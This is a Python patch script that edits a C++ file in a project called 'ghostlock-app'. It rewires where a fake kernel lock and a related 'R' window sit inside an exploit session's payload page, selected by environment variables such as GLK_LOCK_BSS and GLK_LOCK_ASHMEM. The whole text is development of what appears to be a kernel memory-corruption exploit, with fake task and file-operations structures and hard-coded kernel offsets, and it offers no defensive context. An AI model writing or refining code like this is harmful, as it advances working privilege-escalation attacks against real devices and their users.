p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

start = s.find("            const uint64_t clean_lock =")
assert start > 0
end = s.find(";", s.find("fake_lock);", start))
end = s.find(nl, end) + 1
old = s[start:end]

new = nl.join([
    "            /* lock = payload_base + GLK_LOCK_PAGE_OFF.  The payload page's",
    "             * first 0x20 bytes are not the zero window the shape needs (the",
    "             * page also hosts fake_w0/fake_task/fops), so the lock lives in a",
    "             * dedicated tail window that the build never touches.  R sits in",
    "             * the same page at +0xE80, far enough away that the lock's",
    "             * wait_lock/rb_leftmost/owner fields stay zero. */",
    "            const auto page_off = [](const char *name, uint64_t dflt) {",
    "                const char *v = std::getenv(name);",
    "                return (v != nullptr) ? static_cast<uint64_t>(std::strtoull(v, nullptr, 16))",
    "                                      : dflt;",
    "            };",
    "            const uint64_t clean_lock =",
    "                    std::getenv(\"GLK_LOCK_BSS\") != nullptr",
    "                        ? clean_alias(0x03d2e808ULL)",
    "                    : std::getenv(\"GLK_LOCK_ASHMEM\") != nullptr",
    "                        ? clean_alias(static_cast<uint64_t>(",
    "                                              ::ghostlock::kernel::ASHMEM_MISC_FOPS_OFF) - 8ULL)",
    "                    : std::getenv(\"GLK_LOCK_PAGE0\") != nullptr",
    "                        ? static_cast<uint64_t>(",
    "                                  session::g_exploit_session.heap.current.fake_lock)",
    "                        : static_cast<uint64_t>(",
    "                                  session::g_exploit_session.heap.current.base) +",
    "                                  page_off(\"GLK_LOCK_PAGE_OFF\", 0xE00ULL);",
])
s = s[:start] + new + s[end:]

# R default: page + 0xE80 (was the fixed 0xF00 tail via GLK_CLEAN_SAFE_R)
s = s.replace('                                  session::g_exploit_session.heap.current.base) + 0xF00ULL',
              '                                  session::g_exploit_session.heap.current.base) + 0xE80ULL')

open(p, 'w', encoding='utf-8', newline='').write(s)
print("page-relative lock/R windows wired")
